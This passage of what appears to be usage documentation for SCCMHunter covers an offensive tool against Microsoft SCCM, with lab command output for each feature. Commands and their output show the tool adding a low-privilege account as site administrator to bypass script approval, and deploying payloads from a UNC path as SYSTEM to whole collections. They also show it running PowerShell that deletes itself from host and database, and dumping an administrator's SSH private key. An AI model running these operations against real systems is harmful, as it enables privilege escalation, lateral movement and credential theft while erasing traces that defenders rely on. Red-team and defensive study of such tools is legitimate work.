                    | INTERNAL.LAB     | LAB                   | administrator       | CA       |     16777223 | ca.internal.lab       |                                                                                               
                    +------------------+-----------------------+---------------------+----------+--------------+-----------------------+                                                                                               
                    | INTERNAL.LAB     | LAB                   | administrator       | PROVIDER |     16777224 | provider.internal.lab |                                                                                               
                    +------------------+-----------------------+---------------------+----------+--------------+-----------------------+                                                                                               
                    | INTERNAL.LAB     | LAB                   | administrator       | WSUS     |     16777226 | wsus.internal.lab     |                                                                                               
                    +------------------+-----------------------+---------------------+----------+--------------+-----------------------+                                                                                               
() (C:\) >> 
```

# get_puser
### Description
Query SCCM for any enrolled client where the supplied user account is configured as the primary user.

### Usage

get_puser [username]

### Example
```
() (C:\) >> get_puser lowpriv
[19:58:20] INFO     [-] Primary user data for lowpriv not found. Pulling from the API.                                                                                                                                                 
[19:58:20] INFO     [*] Collecting primary users...                                                                                                                                                                                    
[19:58:21] INFO     +------------+--------------------------+--------------+----------------+------------------+                                                                                                                       
                    | IsActive   |   RelationshipResourceID |   ResourceID | ResourceName   | UniqueUserName   |                                                                                                                       
                    +============+==========================+==============+================+==================+                                                                                                                       
                    | True       |                 25165830 |     16777250 | DEV            | lab\lowpriv      |                                                                                                                       
                    +------------+--------------------------+--------------+----------------+------------------+                                                                                                                       
() (C:\) >> 
```

# get_user 

### Description

Query SCCM for details for a provided username. If the request is the first time the user has been queried, the data is pulled from the API. Otherwise, the results are stored in a local database to avoid unnecessary queries.

### Usage

get_user [username]

### Example
```
() (C:\) >> get_user lowpriv
[19:59:01] INFO     [*] Collecting users...                                                                                                                                                                                            
[19:59:02] INFO     [+] User found.                                                                                                                                                                                                    
[19:59:02] INFO     ------------------------------------------                                                                                                                                                                         
                    DistinguishedName: CN=lowpriv,CN=Users,DC=internal,DC=lab                                                                                                                                                          
                    FullDomainName: INTERNAL.LAB                                                                                                                                                                                       
                    FullUserName: lowpriv                                                                                                                                                                                              
                    Mail:                                                                                                                                                                                                              
                    NetworkOperatingSystem: Windows NT                                                                                                                                                                                 
                    ResourceId: 2063597570                                                                                                                                                                                             
                    sid: S-1-5-21-4004054868-2969153893-1580793631-1113                                                                                                                                                                
                    UniqueUserName: LAB\lowpriv                                                                                                                                                                                        
                    UserAccountControl: 512                                                                                                                                                                                            
                    UserName: lowpriv                                                                                                                                                                                                  
                    UserPrincipalName: None                                                                                                                                                                                            
                    ------------------------------------------                                                                                                                                                                         
() (C:\) >> 
```

# add_admin

### Description
Add a provied account as a site server admin. This is useful for the scripts module where SCCM is configured to require a secondary account for script approval (default setting). The account type is not limited to a traditional user account and can be a machine. 
### Usage
add_admin [username] [sid]

### Example

```
() (C:\) >> show_admins 
[22:47:42] INFO     Tasked SCCM to list current SMS Admins.                                                                                                                                                                            
[22:47:43] INFO     Current Full Admin Users:                                                                                                                                                                                          
[22:47:43] INFO     LAB\Administrator                                                                                                                                                                                                  
() (C:\) >> add_admin lowpriv S-1-5-21-4004054868-2969153893-1580793631-1113
[22:47:47] INFO     Tasked SCCM to add lowpriv as an administrative user.                                                                                                                                                              
[22:47:49] INFO     [+] Successfully added lowpriv as an admin.                                                                                                                                                                        
() (C:\) >> show_admins 
[22:47:51] INFO     Tasked SCCM to list current SMS Admins.                                                                                                                                                                            
[22:47:52] INFO     Current Full Admin Users:                                                                                                                                                                                          
[22:47:52] INFO     LAB\Administrator                                                                                                                                                                                                  
[22:47:52] INFO     lowpriv                                                                                                                                                                                                            
() (C:\) >> 

```

# application

### Description
Installs an application on a target host. By default, execution context is the logged on user(s). You can adjust this to run as `NT AUTHORITY\SYSTEM` if you prefer. You may also specifiy an existing collection to run this against. WARNING: If that collection has 1,000 members your payload will be executed on 1,000 endpoints (if you do this tell me about it). If your target resourceID is a user account your collection type must be user and vice versa. 

### Usage

```
() (C:\) >> help application
usage: application [-h] [-t TARGET] [-c {user,device}] [-p PATH] [-s] [-n NAME] [--collection-id COLLECTION_ID]

Run application on target

options:
  -h, --help            show this help message and exit
  -t, --target TARGET   ResourceID to target for application deployment
  -c, --collection-type {user,device}
                        Collection type to create for application deployment
  -p, --path PATH       Command or UNC path of the binary/script to execute. Ex: \\10.10.10.10\payload.exe
  -s, --system          Run the application as NT AUTHORITY\SYSTEM
  -n, --name NAME       Name of the application
  --collection-id COLLECTION_ID
                        Id of existing collection to target
```

### Example


```
() (C:\) >> application -t 16777223 -c device -p whoami.exe -n wiki_example 
[14:56:25] INFO     [*] Creating new device collection: device_9ca2ec90-a5ce-4c62-a1f8-6a714bff79a1                                                                                                       
[14:56:26] INFO     [+] Successfully created collection                                                                                                                                                   
[14:56:27] INFO     [+] Added  16777223 to device_9ca2ec90-a5ce-4c62-a1f8-6a714bff79a1                                                                                                                    
[14:56:27] INFO     [*] Waiting for new collection member to become available                                                                                                                             
[14:56:32] INFO     [*] New collection member is not available yet... trying again in 5 seconds                                                                                                           
[14:56:38] INFO     [+] Successfully added  16777223 to device_9ca2ec90-a5ce-4c62-a1f8-6a714bff79a1                                                                                                       
[14:56:38] INFO     [*] Checking if application already exists                                                                                                                                            
[14:56:38] INFO     [*] Creating new application: Application_59d35ca8-afd5-41cc-b65b-911b861c4462                                                                                                        
[14:56:38] INFO     [*] Application path: whoami.exe                                                                                                                                                      
[14:56:38] INFO     [*] Updated application to run in the context of User                                                                                                                                 
[14:56:54] INFO     [*] Successfully created application                                                                                                                                                  
[14:56:54] INFO     [+] Creating new deployment of wiki_example to device_9ca2ec90-a5ce-4c62-a1f8-6a714bff79a1 (12300015)                                                                                 
[14:56:56] INFO     [+] Successfully created deployment of wiki_example to device_9ca2ec90-a5ce-4c62-a1f8-6a714bff79a1 (12300015)                                                                         
[14:56:56] INFO     [*] New deployment name: wiki_example_12300015_Install                                                                                                                                
[14:56:56] INFO     [*] Forcing all members of wiki_example_12300015_Install to retrieve machine policy and execute any new applications available                                                        
[14:56:56] INFO     [*] Waiting for new deployment to become available...                                                                                                                                 
[14:57:01] INFO     [+] New deployment is available, waiting 30 seconds for updated policy to become available                                                                                            
[14:57:31] INFO     [+] Waiting 1 minute for execution to complete...                                                                                                                                     
[14:58:31] INFO     [*] Cleaning up                                                                                                                                                                       
[14:58:32] INFO     [+] Deleted the wiki_example_12300015_Install deployment                                                                                                                              
[14:58:43] INFO     [+] Deleted the wiki_example application                                                                                                                                              
[14:58:48] INFO     [+] Deleted the device_9ca2ec90-a5ce-4c62-a1f8-6a714bff79a1 collection                                                                                                                
[14:58:48] INFO     [+] Completed execution 
```

# delete_admin
### Description
Remove a target administrator account from SCCM. Note: cannot be performed against itself.

### Usage
placeholder
### Example
placeholder


# delete_script

### Description
Deletes a target script. You'll need the script's GUID which can be pulled with `list_script`.

### Usage
```
() (C:\) >> help delete_script
usage: delete_script [-h] script_guid

Delete a script from the SCCM server. delete_script (GUID)

positional arguments:
  script_guid  GUID of target script to delete. Use `list_scripts` to get the GUID.

options:
  -h, --help   show this help message and exit
```

### Example
1. Get the script guid you want to delete

```
() (C:\) >> list_scripts 
[15:01:20] INFO     [+] Retrieved existing scripts.                                                                                                                                                       
[15:01:20] INFO     +-----------------+------------+----------------------------+---------------------+--------------------------------------+--------------+                                             
                    |   ApprovalState | Approver   | Author                     | ScriptDescription   | ScriptGuid                           | ScriptName   |                                             
                    +=================+============+============================+=====================+======================================+==============+                                             
                    |               0 |            | unsigned-sh0rt\domainadmin |                     | 403006D9-4554-40BD-A870-27AF9EADBE2B | delete_me    |                                             
                    +-----------------+------------+----------------------------+---------------------+--------------------------------------+--------------+                                             
                    |               3 | CM         | CM                         |                     | 7DC6B6F1-E7F6-43C1-96E0-E1D16BC25C14 | CMPivot      |                                             
                    +-----------------+------------+----------------------------+---------------------+--------------------------------------+--------------+ 
```
2. Delete the script with the guid


```
() (C:\) >> delete_script 403006D9-4554-40BD-A870-27AF9EADBE2B
[15:03:59] INFO     [+] Script with GUID 403006D9-4554-40BD-A870-27AF9EADBE2B deleted.                                                                                                                    
() (C:\) >> 

```

# get_consoleinstaller

### Description
Downloads the SCCM console installer MSI. Useful if you want to proxy the console in and don't have a lab to pull the installer from.

### Usage

```
get_consoleinstaller
```

### Example

```
() (C:\) >> get_consoleinstaller 
[15:07:44] INFO     Downloading adminconsole installation files                                                                                                                                                          
[+] Block 1: 4194304 bytes
[+] Block 2: 4194304 bytes
[+] Block 3: 4194304 bytes
[+] Block 4: 4194304 bytes
[+] Block 5: 4194304 bytes
[+] Block 6: 4194304 bytes
[+] Block 7: 4194304 bytes
[+] Block 8: 4194304 bytes
[+] Block 9: 4194304 bytes
[+] Block 10: 4194304 bytes
[+] Block 11: 4194304 bytes
[+] Block 12: 4194304 bytes
[+] Block 13: 4194304 bytes
[+] Block 14: 4194304 bytes
[+] Block 15: 4194304 bytes
[+] Block 16: 3198976 bytes
[+] Block 17: 0 bytes
[+] Saved 66113536 bytes to adminconsole.msi

```

# get_sccmversion

### Description
Pulls the version number for the SCCM installation. Useful if you're checking to see if the installation is vulnerable to recent CVEs.

### Usage

get_sccmversion

### Example

```
() (C:\) >> get_sccmversion 
[15:09:10] INFO     Tasked SCCM to show console version                                                                                                                                                                  
{
    "@odata.context": "https://sccm-sitesrv.unsigned-sh0rt.net/AdminService/wmi/$metadata#__PARAMETERS",
    "ReturnValue": 0,
    "VersionString": "5.00.9141.1002"
}
() (C:\) >> 
```

# get_script
### Description

# list_scripts
### Description
List all of the scripts from SCCM. 

### Usage
list_scripts

### Example

```
() (C:\) >> list_scripts 
[15:13:05] INFO     [+] Retrieved existing scripts.                                                                                                                                                                      
[15:13:05] INFO     +-----------------+------------+----------------------------+---------------------+--------------------------------------+--------------+                                                            
                    |   ApprovalState | Approver   | Author                     | ScriptDescription   | ScriptGuid                           | ScriptName   |                                                            
                    +=================+============+============================+=====================+======================================+==============+                                                            
                    |               0 |            | unsigned-sh0rt\domainadmin |                     | 0067BF71-DA0B-4081-9E40-126B27392FD7 | wiki_demo    |                                                            
                    +-----------------+------------+----------------------------+---------------------+--------------------------------------+--------------+                                                            
                    |               3 | CM         | CM                         |                     | 7DC6B6F1-E7F6-43C1-96E0-E1D16BC25C14 | CMPivot      |                                                            
                    +-----------------+------------+----------------------------+---------------------+--------------------------------------+--------------+  
```

###
# script
### Description
Execute a provided PowerShell script on a target host. The script is intended to be self deleting from the remote host as well as from the site database. If the hierarchy is configured to require script approval (default) alternate credentials must be specified to approve the script. Alternate credentials can be obtained by using the `add_admin` command to add a secondary account as an administrator.
### Usage
script [/path/to/script]

### Examples
#### Script approval not required
```

() (C:\) >> interact 16777221
(16777221) (C:\) >> shell cat /root/test.txt
whoami
(16777221) (C:\) >> script /root/test.txt
[14:13:36] INFO     [+] Updates script created successfully with GUID 405cde91-bb42-4d2f-9acd-7b3b3789ccd4.                                                                                        
[14:13:36] DEBUG    [*] Using alternate credentials to approve script.                                                                                                                             
[14:13:38] INFO     [+] Script with guid 405cde91-bb42-4d2f-9acd-7b3b3789ccd4 approved.                                                                                                            
[14:13:40] INFO     [+] Script with guid 405cde91-bb42-4d2f-9acd-7b3b3789ccd4 executed.                                                                                                            
[14:13:40] DEBUG    [+] Got OperationID: 16779568                                                                                                                                                  
[14:13:58] INFO     [+] Got result:                                                                                                                                                                
[14:13:58] INFO     nt authority\\system                                                                                                                                                           
[14:13:59] INFO     [+] Script with GUID 405cde91-bb42-4d2f-9acd-7b3b3789ccd4 deleted.                                                                                                             
(16777221) (C:\) >> 
```

#### Script approval required


Script execution fails
```
(16777221) (C:\) >> script /root/test.txt
[22:57:31] INFO     [+] Updates script created successfully with GUID c6006c4a-5590-4cac-9b49-48b86e80064f.                                                                                                                            
[22:57:35] INFO     [-] Hierarchy settings do not allow author's to approve their own scripts. All custom script execution will fail.                                                                                                  
[22:57:35] INFO     [*] Try using alternate approval credentials.                                                                                                                                                                      
[22:57:38] INFO     [+] Script with GUID c6006c4a-5590-4cac-9b49-48b86e80064f deleted.                                                                                                                                                 
(16777221) (C:\) >> 
```
Exit and provide alternate approval credentials. Run script again.

```
(16777221) (C:\) >> exit
                                                                                                                                                                                                                                       
┌──(root㉿kali)-[/opt/sccmhunter]
└─# python3 sccmhunter.py admin -u lab\\administrator -p P@ssw0rd -ip 10.10.100.9 -au lowpriv -ap P@ssw0rd -debug
SCCMHunter vdev0.0.3 by @garrfoster
[14:13:07] DEBUG    [*] Database built.                                                                                                                                                            
[14:13:07] INFO     [!] Enter help for extra shell commands                                                                                                                                        
() C:\ >> shell nano /root/test.txt
() (C:\) >> interact 16777221
(16777221) (C:\) >> script /root/test.txt
[14:13:36] INFO     [+] Updates script created successfully with GUID 405cde91-bb42-4d2f-9acd-7b3b3789ccd4.                                                                                        
[14:13:36] DEBUG    [*] Using alternate credentials to approve script.                                                                                                                             
[14:13:38] INFO     [+] Script with guid 405cde91-bb42-4d2f-9acd-7b3b3789ccd4 approved.                                                                                                            
[14:13:40] INFO     [+] Script with guid 405cde91-bb42-4d2f-9acd-7b3b3789ccd4 executed.                                                                                                            
[14:13:40] DEBUG    [+] Got OperationID: 16779568                                                                                                                                                  
[14:13:58] INFO     [+] Got result:                                                                                                                                                                
[14:13:58] INFO     nt authority\\system                                                                                                                                                           
[14:13:59] INFO     [+] Script with GUID 405cde91-bb42-4d2f-9acd-7b3b3789ccd4 deleted.                                                                                                             
(16777221) (C:\) >> 
```
# show_admins
### Description
Show the current SCCM admin accounts.
### Usage
show_admins
### Example
```
() C:\ >> show_admins
[22:13:53] INFO     Tasked SCCM to list current SMS Admins.                                                                                                                                     
[22:13:53] INFO     Current Full Admin Users:                                                                                                                                                   
[22:13:53] INFO     LAB\Administrator                                                                                                                                                           
() (C:\) >> 
```

# show_consoleconnections
### Description
Shows the currently signed in admin users and where they're signed in from.

### Usage 

show_consoleconnections

### Example

```
() (C:\) >> show_consoleconnections 
[15:15:03] INFO     Tasked SCCM to list all SCCM console connections                                                                                                                                                     
[15:15:04] INFO     +------------------+---------------------------------+-----------------------------------+----------------------------+                                                                              
                    | ConsoleVersion   | MachineName                     | Source                            | UserName                   |                                                                              
                    +==================+=================================+===================================+============================+                                                                              
                    | 5.2303.1089.1000 | sccm-sitesrv.unsigned-sh0rt.net | powershell                        | unsigned-sh0rt\domainadmin |                                                                              
                    +------------------+---------------------------------+-----------------------------------+----------------------------+                                                                              
                    | 5.2509.1036.1200 | sccm-sitesrv.unsigned-sh0rt.net | Microsoft.ConfigurationManagement | unsigned-sh0rt\domainadmin |                                                                              
                    +------------------+---------------------------------+-----------------------------------+----------------------------+                                                                              
() (C:\) >> 
```
# show_rbac
### Description
Shows all users and groups that have been delegated permissions. 

### Usage
show_rbac

### Example

```
() (C:\) >> show_rbac
[15:17:07] INFO     Tasked SCCM to list all RBAC                                                                                                                                                                         
[15:17:07] INFO     +-----------------+----------------------------+------------------------------------------------+                                                                                                    
                    | CategoryNames   | LogonName                  | RoleNames                                      |                                                                                                    
                    +=================+============================+================================================+                                                                                                    
                    | ['All']         | unsigned-sh0rt\domainadmin | ['Full Administrator']                         |                                                                                                    
                    +-----------------+----------------------------+------------------------------------------------+                                                                                                    
                    | ['Default']     | unsigned-sh0rt\domainuser  | ['Read-only Analyst', 'CMPivot Administrator'] |                                                                                                    
                    +-----------------+----------------------------+------------------------------------------------+ 
```


# interact
### Description 
Sets the target device for command line interactions to a specified ResourceID. This setting must be configured prior to any remote enumeration or script execution.

### Usage

interact [ResourceID]

### Example
In the below example, the `dp` device is queried. In the result the `16777221` is returned. The operator can now interact with that device and configure the command line. 


```
() (C:\) >> get_device dp
[19:54:23] INFO     ------------------------------------------                                                                                                                                                                         
                    Active: 1                                                                                                                                                                                                          
                    Client: 1                                                                                                                                                                                                          
                    DistinguishedName: CN=DP,OU=SCCM_SiteSystems,DC=internal,DC=lab                                                                                                                                                    
                    FullDomainName: INTERNAL.LAB                                                                                                                                                                                       
                    IPAddresses: 10.10.100.11                                                                                                                                                                                          
                    LastLogonUserDomain: LAB                                                                                                                                                                                           
                    LastLogonUserName: administrator                                                                                                                                                                                   
                    Name: DP                                                                                                                                                                                                           
                    OperatingSystemNameandVersion: Microsoft Windows NT Server 10.0                                                                                                                                                    
                    PrimaryGroupID: 515                                                                                                                                                                                                
                    ResourceId: 16777221                                                                                                                                                                                               
                    ResourceNames: dp.internal.lab                                                                                                                                                                                     
                    SID: S-1-5-21-4004054868-2969153893-1580793631-1105                                                                                                                                                                
                    SMSInstalledSites: LAB                                                                                                                                                                                             
                    SMSUniqueIdentifier: GUID:7484EE6B-8D62-40CE-97A4-079F30EDA5A0                                                                                                                                                     
                    ------------------------------------------                                                                                                                                                                         
() (C:\) >> interact 16777221
(16777221) (C:\) >> 
```

# administrators
### Description 
Query the interactive device for members of the device's local administrators group.

### Usage
administrators

### Example
```
(16777221) (C:\) >> administrators 
[19:38:17] INFO     Tasked SCCM to run Administrators.                                                                                                                                         
[19:38:19] INFO     Got OperationId 16779666. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:38:29] INFO     No results yet, sleeping 10 seconds.                                                                                                                                       
[19:38:41] INFO     +---------------+----------------------+-------------------+----------+                                                                                                    
                    | ObjectClass   | Name                 | PrincipalSource   | Device   |                                                                                                    
                    +===============+======================+===================+==========+                                                                                                    
                    | User          | DP\Administrator     | Local             | DP       |                                                                                                    
                    +---------------+----------------------+-------------------+----------+                                                                                                    
                    | Group         | LAB\Domain Admins    | ActiveDirectory   | DP       |                                                                                                    
                    +---------------+----------------------+-------------------+----------+                                                                                                    
                    | Group         | LAB\SCCM_SiteServers | ActiveDirectory   | DP       |                                                                                                    
                    +---------------+----------------------+-------------------+----------+  
```

# cat
### Description 
Display the contents of a file on the interactive device. The command line must be configured with the path to the file contents directory. For example, if the file you want to display is in "C:\Windows\Temp", you must issue a `cd` command to configure the command line with that file path in addition to the interactive device. NOTE: SCCM limits the result returned from scripts to 4KB. If the file size is larger it will be truncated or unreliable. Additionally, since scripts are used, you may need to supply alternate credentials. See scripts for more information.

### Usage
cat [filename]
### Example
```
(16777221) (C:\) >> cd C:\Users\administrator.LAB\.ssh
(16777221) (C:\Users\administrator.LAB\.ssh\) >> cat id_rsa
[23:21:41] INFO     Tasked SCCM to show id_rsa                                                                                                                                                                                         
[23:21:43] INFO     [+] Updates script created successfully with GUID 22057b18-d704-4734-ac35-2641eae96fb4.                                                                                                                            
[23:21:47] INFO     [+] Script with guid 22057b18-d704-4734-ac35-2641eae96fb4 approved.                                                                                                                                                
[23:21:49] INFO     [+] Script with guid 22057b18-d704-4734-ac35-2641eae96fb4 executed.                                                                                                                                                
[23:22:08] INFO     [+] Got result:                                                                                                                                                                                                    
[23:22:08] INFO     -----BEGIN OPENSSH PRIVATE KEY-----                                                                                                                                                                                
                    b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn                                                                                                                                             
                    NhAAAAAwEAAQAAAYEAv0P8SG6b1AfXaWVmslD32pxVgncux1cxgNv6CnnG/OxDvAQdsBiB                                                                                                                                             
                    Pf2D3u8PjEkjH2x9N5te3sc5SK/3umM3RKu0QZ0fa6wbyUigPyq5NyRuNF9ky84A8OOrik                                                                                                                                             
                    0XBUtqt2sdQWRP4OJsN7YK6W2e5SMu0MJfveId6OmReYayVEMt4KSrYpQ62TGqwPOu56r9                                                                                                                                             
                    VSSu8l36fK7+nKzFCq2LeqCHD9/kXlbggRJZZdINgWX3IPpd9mqUKy74HBSXrgIjPaF76I                                                                                                                                             
                    4wuIIkFaMpQ1L5BBOZt/EgI//0PPkcGRlnevK+9G9gFfcQFN59BB0YGMjTNJ0zvtJswY7u                                                                                                                                             
                    gAkRINBoUPZFg0QlHa8a6zDF1v4uUrH0+2G43lLk90fyO4GfCSyGrYV33nfnIR1mYuPjFW                                                                                                                                             
                    xmhOiIV4F/sprTjR0v1YUxWVUfJIC0yG4ZIpWqr2Mh9tiuHgAlknJftecpnEaJlmWZKcvv                                                                                                                                             
                    nbKP+fsqgT2UP7bTAh0kcYE4M+gz1puYJoLyrFvLAAAFkMzZOuvM2TrrAAAAB3NzaC1yc2                                                                                                                                             
                    EAAAGBAL9D/Ehum9QH12llZrJQ99qcVYJ3LsdXMYDb+gp5xvzsQ7wEHbAYgT39g97vD4xJ                                                                                                                                             
                    Ix9sfTebXt7HOUiv97pjN0SrtEGdH2usG8lIoD8quTckbjRfZMvOAPDjq4pNFwVLardrHU                                                                                                                                             
                    FkT+DibDe2CultnuUjLtDCX73iHejpkXmGslRDLeCkq2KUOtkxqsDzrueq/VUkrvJd+nyu                                                                                                                                             
                    /pysxQqti3qghw/f5F5W4IESWWXSDYFl9yD6XfZqlCsu+BwUl64CIz2he+iOMLiCJBWjKU                                                                                                                                             
                    NS+QQTmbfxICP/9Dz5HBkZZ3ryvvRvYBX3EBTefQQdGBjI0zSdM77SbMGO7oAJESDQaFD2                                                                                                                                             
                    RYNEJR2vGuswxdb+LlKx9PthuN5S5PdH8juBnwkshq2Fd9535yEdZmLj4xVsZoToiFeBf7                                                                                                                                             
                    Ka040dL9WFMVlVHySAtMhuGSKVqq9jIfbYrh4AJZJyX7XnKZxGiZZlmSnL752yj/n7KoE9                                                                                                                                             
                    lD+20wIdJHGBODPoM9abmCaC8qxbywAAAAMBAAEAAAGBAIjAiT8Ypp4BRUl8UOMp9Sz/Hj                                                                                                                                             
                    x8DpxEgYaKwcp/q4DnRL7Hipp/ytiRzJm2/7zkBhLPtO/vTPOoKhMIje1cRwX4ZpeLSg3o                                                                                                                                             
                    Lq3KGZlQaME+cPVNR3pYvl99yQbHe7AzbgfatD4vBNXbzlg+9qpT0Iowj6Z/c4kGhTAk3/                                                                                                                                             
                    iuEA8jQUgfNNL0/OaSFm6DTQkjPqKD6fosq44+aJmJBhFOaC2zXR5CjLvPDhH7FqQwfauJ                                                                                                                                             
                    Rhr0J/6p0WrW2Frrdk/aAi/+pZ9UFqt2o4DD+zykEIJOoc6eKNGe+aUyynGM8KXC/P4e1U                                                                                                                                             
                    qogDHufaok0Nhhwp/TliazP80FMwYEib1uKdxinT1k1JaLYDfdptPaYWDBxBgnvFmsAEsH                                                                                                                                             
                    ePz8oc3nNePRR48PhfH/yqeUB8QryDkr6ril2E0UmqF2YU2fj7ZHx2JM3prPKx8vBiNrrG                                                                                                                                             
                    ZyyYcaYESiXbMXZ2/betlp0R3nQ1gTmv/vaqsN1wy8W8OBcQYz33SDq4j/xPkFcZBQoQAA                                                                                                                                             
                    AMAY/+54mljzB4VtLznw8y5A3vxFoQZM4Jb1FWr4fNXPkR0MS8W6o6bIFve/+b/P7se5m4                                                                                                                                             
                    QSrtCbKck8aQj1lb2apYAs9q899iQH4AZzz8x0taubQbpgA7eOkOB59zhom1biUi+WeU/P                                                                                                                                             
                    H7yKWgMY0evTigMSKDNmUoxXE8+Ay4Azm5pj8cL5oUWhVqwX/oJ67pIqpRCBPn7BXWz8i5                                                                                                                                             
                    NGSHaGfknMQhk2oT0+sYJrYDaFqF/YqQBgEbMUgbTI1uTvnKIAAADBAN5ZvoyiNYiNelQF                                                                                                                                             
                    Iv6S7FZIyu/OTGgQui6QxneWAcKEF53s3MP9KkzY9cx4JkWVik8+MC0MEqH8ds4HiYOIQG                                                                                                                                             
                    njJddl1AU43eO+w3whirOkorlPOat/ec1J11iRVUk59rm3Cahm4C/OX//jTbNsZ7EqyClU                                                                                                                                             
                    xqcSLe+k5OkTWllAKr6H1lTiLAidQBkm3sDMObDkiYeyKsPApL81hVPnpYizWSjGhlah7c                                                                                                                                             
                    VraPqUNWtDXOParqUq6kPKOwuoqOIfcwAAAMEA3DX0Bm71bnLqP6BA5b85R4NCcbp7GTdb                                                                                                                                             
                    gz5eBUxyPQ/I2AYrz8aMdvbP7jyRbHnMul+rbwU+NE4v0wG9GbQzxuHbizVWKHKeFWNwsd                                                                                                                                             
                    pkeFf6c77iL6Tv2fTROkFhlroKPNKY0rzPYiCo4UyohnFYmyP4S+Rci8vpsAol53fllpaJ                                                                                                                                             
                    EMw09ZBUefL3uURnY3bTXkfroxCG0nULuVptxffvBQ/Lv9+efnrYIS890gEqm+zMxGu7ae                                                                                                                                             
                    ZLdczteWBuaAxJAAAAFGxhYlxhZG1pbmlzdHJhdG9yQGRwAQIDBAUG                                                                                                                                                             
                    -----END OPENSSH PRIVATE KEY-----                                                                                                                                                                                  
[23:22:12] INFO     [+] Script with GUID 22057b18-d704-4734-ac35-2641eae96fb4 deleted.                                                                                                                                                 
(16777221) (C:\Users\administrator.LAB\.ssh\) >> 
```


# cd
### Description
Change directories on the command line. This is required for both the `ls` and `cat` commands.

### Usage

cd [filepath]

### Example
```
(16777221) (C:\) >> cd C:\Users
(16777221) (C:\Users\) >> ls
[23:25:28] INFO     Tasked SCCM to list files in C:\Users\.                                                                                                                                                                            
[23:25:28] INFO     Got OperationId 16779694. Sleeping 10 seconds to wait for host to call home.                                                                                                                                       
[23:25:41] INFO     +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
                    | FileName                   | Mode   | LastWriteTime       |   Size | Device   |                                                                                                                                  
                    +============================+========+=====================+========+==========+                                                                                                                                  
                    | C:\Users\Administrator     | d----- | 2024-01-27 05:53:07 |      1 | DP       |                                                                                                                                  
                    +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
                    | C:\Users\administrator.LAB | d----- | 2024-02-08 07:21:12 |      1 | DP       |                                                                                                                                  
                    +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
                    | C:\Users\All Users         | d--hsl | 2021-05-08 08:34:03 |      1 | DP       |                                                                                                                                  
                    +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
                    | C:\Users\Default           | d-rh-- | 2024-01-27 21:59:32 |      1 | DP       |                                                                                                                                  
                    +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
                    | C:\Users\Default User      | d--hsl | 2021-05-08 08:34:03 |      1 | DP       |                                                                                                                                  
                    +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
                    | C:\Users\Public            | d-r--- | 2024-01-27 05:53:07 |      1 | DP       |                                                                                                                                  
                    +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
                    | C:\Users\desktop.ini       | -a-hs- | 2021-05-08 08:18:31 |    174 | DP       |                                                                                                                                  
                    +----------------------------+--------+---------------------+--------+----------+                                                                                                                                  
(16777221) (C:\Users\) >> 
```

# console_users
### Description 
Returns data detailing the users that have logged on 

### Usage
console_users
### Example
```
(16777221) (C:\) >> console_users 
[19:39:28] INFO     Tasked SCCM to show all users that have signed in.                                                                                                                         
[19:39:31] INFO     Got OperationId 16779667. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:39:41] INFO     +---------------------+-------------------------+-------------------------------+---------------------------+----------+                                                   
                    | LastConsoleUse      |   NumberOfConsoleLogons | SystemConsoleUser             |   TotalUserConsoleMinutes | Device   |                                                   
                    +=====================+=========================+===============================+===========================+==========+                                                   
                    | 2024-01-27 14:08:00 |                       1 | win-3sflnhdib39\administrator |                       495 | DP       |                                                   
                    +---------------------+-------------------------+-------------------------------+---------------------------+----------+                                                   
                    | 2024-01-28 22:42:35 |                       1 | lab\administrator             |                      2435 | DP       |                                                   
                    +---------------------+-------------------------+-------------------------------+---------------------------+----------+ 
```

# disk
### Description
List available disk drives and space on the interactive system

### Usage
disk
### Example
```
(16777221) (C:\) >> disk
[19:40:23] INFO     Tasked SCCM to show disk information of 16777221.                                                                                                                          
[19:40:24] INFO     Got OperationId 16779668. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:40:35] INFO     +--------+------------------+-------------+-------------+--------------+----------------------+----------+                                                                 
                    | Name   | Description      |        Size |   FreeSpace | Compressed   | VolumeSerialNumber   | Device   |                                                                 
                    +========+==================+=============+=============+==============+======================+==========+                                                                 
                    | C:     | Local Fixed Disk | 53012852736 | 40399273984 | False        | 5E2D550E             | DP       |                                                                 
                    +--------+------------------+-------------+-------------+--------------+----------------------+----------+                                                                 
                    | D:     | CD-ROM Disc      |  5044094976 |           0 | False        | D10C768B             | DP       |                                                                 
                    +--------+------------------+-------------+-------------+--------------+----------------------+----------+
```

# environment
### Description
List environment variables from the interactive system
### Usage
### Example
```
(16777221) (C:\) >> environment 
[19:40:51] INFO     Tasked SCCM to show Environment variables of 16777221.                                                                                                                     
[19:40:53] INFO     Got OperationId 16779669. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:41:03] INFO     No results yet, sleeping 10 seconds.                                                                                                                                       
[19:41:14] INFO     +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | Caption                           | Description                       | Name                   | Status   | SystemVariable   | UserName                     |            
                    VariableValue                                                                                                                              | Device   |                    
                    +===================================+===================================+========================+==========+==================+==============================+============
                    ================================================================================================================================+==========+                               
                    | <SYSTEM>\ComSpec                  | <SYSTEM>\ComSpec                  | ComSpec                | OK       | True             | <SYSTEM>                     |            
                    %SystemRoot%\system32\cmd.exe                                                                                                              | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\DriverData               | <SYSTEM>\DriverData               | DriverData             | OK       | True             | <SYSTEM>                     |            
                    C:\Windows\System32\Drivers\DriverData                                                                                                     | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\OS                       | <SYSTEM>\OS                       | OS                     | OK       | True             | <SYSTEM>                     | Windows_NT 
                    | DP       |                                                                                                                                                               
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
